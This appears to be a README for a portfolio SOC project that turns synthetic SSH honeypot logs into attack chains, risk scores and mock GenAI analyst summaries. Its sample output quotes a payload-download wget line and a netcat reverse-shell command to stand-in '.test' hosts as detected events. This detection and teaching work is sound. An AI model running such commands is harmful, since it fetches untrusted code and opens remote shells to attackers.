# 🛡️ Attack Narrative AI — GenAI SOC Copilot

> *An AI-powered security log analysis engine that transforms raw honeypot and SIEM logs into structured attack narratives, risk scores, and analyst-quality summaries — 100% offline, no API keys required.*

---

## Overview

Attack Narrative AI is a portfolio-grade project demonstrating the application of GenAI and classical ML to the Security Operations Center (SOC) analyst workflow. The system ingests synthetic SSH honeypot logs, detects suspicious events using a hybrid rule-based + ML anomaly detection approach, correlates events into MITRE ATT&CK-inspired attack chains, scores risk using a weighted formula, and generates structured analyst summaries via a mock GenAI provider — all without requiring any external LLM API.

---

## Why This Project?

Modern enterprise SOCs are overwhelmed by alert volume. Tools like **Microsoft Security Copilot**, **Splunk AI**, and **Google Chronicle SIEM** increasingly rely on GenAI to surface the narrative behind raw telemetry — turning thousands of log lines into a one-paragraph analyst brief that shows *what happened, in what order, and what to do about it*.

This project replicates that workflow end-to-end:
- **Detection** → rule engine + IsolationForest anomaly detection
- **Correlation** → session windowing + MITRE stage mapping
- **Narrative generation** → structured mock GenAI provider (data-grounded, no hallucination)
- **Response** → playbook recommendation engine

---

## Architecture

```
┌─────────────────────────────────────────────────────────────┐
│                     DATA INGESTION                          │
│  cowrie_sample.jsonl + synthetic_security_events.csv        │
│            ↓ loader.py                                      │
└────────────────────────┬────────────────────────────────────┘
                         │
┌────────────────────────▼────────────────────────────────────┐
│                   LOG NORMALIZATION                         │
│           log_parser.py → NormalizedEvent (Pydantic)        │
└────────────────────────┬────────────────────────────────────┘
                         │
          ┌──────────────┴──────────────┐
          │                             │
┌─────────▼──────────┐    ┌────────────▼────────────┐
│  RULE-BASED         │    │  ML ANOMALY DETECTION    │
│  DETECTION          │    │  IsolationForest          │
│  rules.py           │    │  anomaly_model.py         │
│  6 rules            │    │  per-session features     │
└─────────┬──────────┘    └────────────┬────────────┘
          └──────────────┬─────────────┘
                         │
┌────────────────────────▼────────────────────────────────────┐
│              ATTACK CHAIN BUILDER (CORE MODULE)             │
│  attack_chain_builder.py                                    │
│  - Group by source_ip                                       │
│  - 30-min session windowing                                 │
│  - MITRE stage inference                                    │
│  - Stage timeline (narrative spine)                         │
└────────────────────────┬────────────────────────────────────┘
                         │
          ┌──────────────┴──────────────┐
          │                             │
┌─────────▼──────────┐    ┌────────────▼────────────┐
│  RISK SCORING       │    │  GENAI SUMMARY           │
│  risk_score.py      │    │  mock_provider.py        │
│  7-factor weighted  │    │  Data-grounded templates │
│  0-10 scale         │    │  No external API needed  │
└─────────┬──────────┘    └────────────┬────────────┘
          └──────────────┬─────────────┘
                         │
┌────────────────────────▼────────────────────────────────────┐
│                   PLAYBOOK ENGINE                           │
│  playbook_engine.py → match rules → response MD            │
└────────────────────────┬────────────────────────────────────┘
                         │
          ┌──────────────┴──────────────┐
          │                             │
┌─────────▼──────────┐    ┌────────────▼────────────┐
│  STREAMLIT          │    │  FASTAPI BACKEND         │
│  DASHBOARD          │    │  /health /analyze        │
│  app/dashboard.py   │    │  src/api/main.py         │
└────────────────────┘    └─────────────────────────┘
```

---

## Features

- **Hybrid detection** — 6 named rules (brute-force, privilege targeting, suspicious commands, payload download, recon, full compromise) + IsolationForest anomaly scoring
- **Attack chain builder** — groups events by IP + time window, maps to MITRE ATT&CK-inspired stages
- **Weighted risk scorer** — 7-factor formula producing a 0–10 score with severity label
- **Mock GenAI provider** — data-grounded analyst summaries, no API key required
- **Playbook engine** — priority-ordered playbook matching per chain
- **Streamlit dashboard** — dark-themed, Plotly gauges, Gantt timelines, simulated SOC actions
- **FastAPI backend** — `/health`, `/analyze`, `/sample-events` with API key auth
- **Evaluation suite** — detection precision/recall/F1 + summary quality checklist
- **Full test suite** — pytest with 35+ assertions across 5 test modules

---

## Prerequisites

- Python 3.11+
- pip

---

## Quick Start

```bash
git clone <repo-url>
cd attack-narrative-ai
pip install -r requirements.txt
cp .env.example .env
streamlit run app/dashboard.py
```

Open http://localhost:8501 → click **Load Demo Logs** in the sidebar.

---

## Running the API Server

```bash
uvicorn src.api.main:app --reload --port 8000
```

API docs at http://localhost:8000/docs

Example:
```bash
curl -H "X-API-Key: demo-key" http://localhost:8000/health
```

---

## Running Tests

```bash
pytest tests/ -v
```

## Running Evaluation

```bash
python -m src.evaluation.evaluate_detection
python -m src.evaluation.evaluate_summaries
```

## Docker

```bash
docker-compose up
```

Dashboard: http://localhost:8501 | API: http://localhost:8000

---

## Sample GenAI Output

```
Executive Summary:
Between 2024-03-15 14:32:00 and 2024-03-15 14:58:00 (duration: 26.0 minutes),
source IP 192.168.10.55 conducted a multi-stage attack achieving a risk score of
9.2/10 (Critical severity). The attack progressed through 6 stages: Credential
Access, Initial Access, Reconnaissance, Execution, Payload Download, C2 Communication,
Possible Compromise. A malicious payload was downloaded and executed. Outbound
command-and-control communication was observed. This incident warrants immediate
investigation and containment.

Technical Timeline:
  [14:32:00] Credential Access: brute_force_attempt: None
  [14:58:33] Initial Access: ssh_login_success: None
  [14:59:00] Payload Download: payload_download: wget http://malware-host.test/payload.sh
  [14:59:30] C2 Communication: c2_connection: nc -e /bin/sh evil-c2.test 4444
  Total failed login attempts: 47 (targeting: root)

Recommended Actions:
  1. IMMEDIATE: Isolate and block source IP 192.168.10.55 at perimeter firewall
  2. IMMEDIATE: Revoke all active sessions from affected host
  3. Quarantine the downloaded payload for static and dynamic analysis
  4. Block outbound traffic to evil-c2.test at DNS and firewall
```

---

## Security & Privacy

- Uses only synthetic/simulated logs. No real hosts, IPs, or credentials.
- All fake domains end in `.test` (reserved, never resolvable).
- All "response actions" are simulated print statements — no network changes occur.
- No API keys committed. Use `.env` (excluded from git).
- Safe to publish on GitHub and demonstrate in a job interview.

---

## Limitations

See [docs/limitations.md](docs/limitations.md).

## Future Improvements

See [docs/future_improvements.md](docs/future_improvements.md).

## Interview Talking Points

See [docs/interview_explanation.md](docs/interview_explanation.md).
